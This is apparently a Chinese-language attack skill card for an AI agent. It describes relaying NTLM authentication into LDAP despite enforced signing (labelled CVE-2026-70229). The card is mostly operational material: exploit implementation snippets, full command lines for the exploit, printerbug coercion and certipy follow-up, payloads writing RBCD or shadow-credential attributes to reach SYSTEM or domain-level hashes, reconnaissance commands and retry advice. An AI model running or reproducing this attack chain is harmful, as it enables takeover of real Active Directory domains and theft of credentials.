---
name: ldap-same-record-relay
aliases: ["开了签名还能不能中继", "同一条记录怎么relay", "ldap强制签名怎么绕", "ntlm中继打ldap"]
description: "Use when LDAP signing is enforced - same-record NTLM relay."
tags: [ldap, signing, relay, ntlm, spnego, rbcd, shadow-credentials, msds-allowedtoactonbehalfofotheridentity, msds-keycredentiallink, ad, domain-escalation, cve-2026-70229, coercion, printerbug, petitpotam]
---

# LDAP Switcheroo (CVE-2026-70229) — 一条 sealed record 里塞 bind + modify，绕过 LDAP signing

前提：**LDAP signing 已强制**（`Domain controller: LDAP server signing requirements = Require signing`），普通 NTLM relay 打不进去。

新打法：**用攻击者自己的 NTLM session key 做 seal key**，把「以被中继机器身份 bind」和「payload modify」拼进**同一条 SASL record**，只 seal 一次。DC 用攻击者 key 验一次 seal（通过）→ 以 record 身份完成 bind → 用 record 权限跑 modify。modify 从未被单独授权检查。

## 前置

| 项 | 要求 |
|---|---|
| 攻击者账号 | 任意能对 DC 做 **NTLM SASL LDAP bind** 的域账号（普通用户即可） |
| 攻击机 | **root**（要监听 TCP/445 接 SMB AUTH） |
| coercion | 自带 / 任选：printerbug / PetitPotam / spoolercoerce / dfscoerce |
| Python | `impacket`（`NTLMAuthChallengeResponse`、`LDAPConnection`、`ldapasn1`）、`pyasn1` |
| 目标 | 域控可达 389/636；机器账户能被强制认证 |

## 载荷二选一

| 开关 | 写入属性 | 打谁 | 后续 |
|---|---|---|---|
| `--rbcd --delegate-to 'CTRL01$'` | `msDS-AllowedToActOnBehalfOfOtherIdentity` | **成员服务器** | `getST.py` S4U2Self + S4U2Proxy → record 上 **SYSTEM** |
| `--shadow` | `msDS-KeyCredentialLink` + `<record>.pfx` | **域控** | `certipy auth -pfx` → TGT + **NT hash（等价 DCSync）** |

`--shadow` 打 DC 是最高价值：一把 pfx 换整个域的 krbtgt 级材料。

## 流程

```
攻击者 ──NTLM SASL bind──▶ DC            ← 这条 session 的 key 就是 seal key
受害机器 ──coerced NTLM AUTH──▶ 攻击机:445  ← 抓 type1/type2/type3
攻击者 ──同一条 sealed record: [bind(type3) + modify(RBCD/shadow)]──▶ DC
                                        ↑ 用攻击者 key 加密整条，只验一次
```

### 关键实现点（读代码才知道的）

**1. 必须在 SPNEGO 里回带真实 DC 的 mech list**

```python
MECH_TYPES = ['NEGOEX', 'MS KRB5', 'KRB5', 'KRB5-U2U', 'NTLMSSP']   # NTLM 放最后
```

NTLM-last 让 `accept` 时 mechList 被 mutate，**严格客户端必须回一个带自己 mechListMIC 的完整 SPNEGO wrapper**。省掉这层包装，Server 2022 的 spooler 直接 RST。

**2. SMB2 header 必须 echo 三个字段**

`CreditCharge`（req[6:8]）、`PID`（req[32:36]）、**DFS flag（0x10，req[16:20]）**。少 DFS flag，严格 spooler 断连。

**3. mechListMIC 原样中继，不需要 record key**

```python
final['ResponseToken'] = unwrap_ntlm(record_token)
if record_token[-20:-16] == b'\xa3\x12\x04\x10':
    final['mechListMIC'] = record_token[-16:]      # 尾部原样搬
token = _ldap_message(_gss_bind(final.getData()))
for m in modifies: token += _ldap_message(m)        # 拼接
conn._socket.sendall(conn.encrypt(token))           # 用攻击者 key 一次 seal
```

**4. 应答逐条读**：bind 一条 result、每个 modify 一条，分别判 `resultCode`。

## 用法

```bash
# 终端 1：listener（攻击者账号开 seal 会话，等 coercion）
python3 CVE-2026-70229.py -t ldap://10.0.0.10 -u jdoe -p 'Passw0rd!' -d CORP \
    --rbcd --delegate-to 'CTRL01$' --listen-ip 10.0.0.99

# 终端 2：任选 coercion（工具不自带）
printerbug.py 'CORP/jdoe:Passw0rd!'@10.0.0.50 10.0.0.99

# shadow 变体后续
certipy auth -pfx out/DC01.pfx -dc-ip 10.0.0.10
```

过滤 record：`--expect 'SRV01$'`（不匹配直接 abort，**什么都不写**）。
coercion 目标必须是**该 record 从未联系过的地址**，否则客户端跳过 NTLM（走 Kerberos），抓不到 type3。

## 可靠性

**~50% 失败率**（`INSUFF_ACCESS_RIGHTS`），同一条命令原样重跑即可。失败时**零副作用**——不会写半个属性。这个不确定性来自 DC 处理顺序，不是网络问题，重试是正确动作。

## 判面

```bash
# 1. signing 是否强制（没强制就走普通 ntlmrelayx，别用这把重锤）
nxc ldap 10.0.0.10 -u jdoe -p 'Passw0rd!' -d CORP -M ldap-checker

# 2. 目标机器有没有可用 coercion 面
nxc smb 10.0.0.50 -u jdoe -p 'Passw0rd!' -d CORP -M spooler

# 3. 攻击者账号能不能 NTLM bind LDAP（有些域禁了 NTLM over LDAP）
ldapsearch -H ldap://10.0.0.10 -Y NTLM -U CORP\\jdoe -w 'Passw0rd!' -b '' -s base
```

## 与同类卡的关系

- `ntlm-relay-attack` / `ntlm-relay-coercion` — 基础中继与强制认证。本卡是 **signing 强制下的绕法**。
- AD CS 族 — 本卡 `--shadow` 之后接 ESC 族拿 TGT。
- `active-directory-kerberos-attacks` — RBCD 之后接 S4U。

## 交付证据

```
signing：required（否则走普通 relay）
seal key：攻击者 CORP\jdoe 的 NTLM session key
expected record：SRV01$（--expect 过滤）
verdicts：Bind=success · Modify-1=success · read_back=true
payload：RBCD → msDS-AllowedToActOnBehalfOfOtherIdentity = S-1-5-21-...-1105
后续：getST.py -impersonate Administrator → SYSTEM on SRV01$
重试次数：2（首次 INSUFF_ACCESS_RIGHTS，原样重跑成功）
```

## 参考

- SpecterOps, "Signed, Sealed, and Relayed, NTLM-style: Bypassing LDAP Signing Through Reauthentication"（2026-10-23）
- 原工具：`https://github.com/grayhatkiller/switcheroo`
- PoC：`https://github.com/oosh4rpzoo/cve-2026-70229`（788 行，含完整 SMB2 wire + SPNEGO 构造）
